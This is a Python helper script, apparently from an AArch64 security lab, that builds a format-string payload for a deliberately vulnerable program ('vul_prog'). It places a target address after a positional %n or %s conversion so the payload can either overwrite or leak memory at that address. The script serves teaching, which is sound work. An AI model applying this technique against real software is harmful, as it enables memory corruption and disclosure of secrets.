#!/usr/bin/env python3
# build_string.py -- build a format-string payload for the AArch64 lab and write
# it to the file "mystring".  An AArch64 address has two trailing zero bytes, so
# scanf("%s") cannot carry it if it is typed first; this helper places the 8-byte
# address at the END of the payload (after the conversion that consumes it), where
# the trailing zeros do no harm, and writes the raw bytes to a file you can feed to
# the program:   ./vul_prog < mystring
#
# Edit the three values below, then:   python3 build_string.py
import struct

K0     = 10          # arg slot where your input begins (find it with %N$p)
ADDR   = 0x0000aaaaaaaaaaaa   # target address (e.g. secret[1], printed by vul_prog)
ACTION = 'write'     # 'write' -> %n overwrites *ADDR ; 'leak' -> %s prints *ADDR
VALUE  = 10          # for 'write': the number to store at *ADDR (decimal)

def payload(spec_fmt, lead):
    off = 8
    while True:
        slot = K0 + off // 8
        fmt = ('.' * lead + spec_fmt % slot).encode()
        no = ((len(fmt) + 7) // 8) * 8
        if no == off:
            break
        off = no
    return fmt + b'.' * (off - len(fmt)) + struct.pack('<Q', ADDR)

if ACTION == 'write':
    data = payload('%%%d$n', VALUE)
else:
    data = payload('%%%d$s', 0)

open('mystring', 'wb').write(data)
print('wrote mystring (%d bytes)' % len(data))
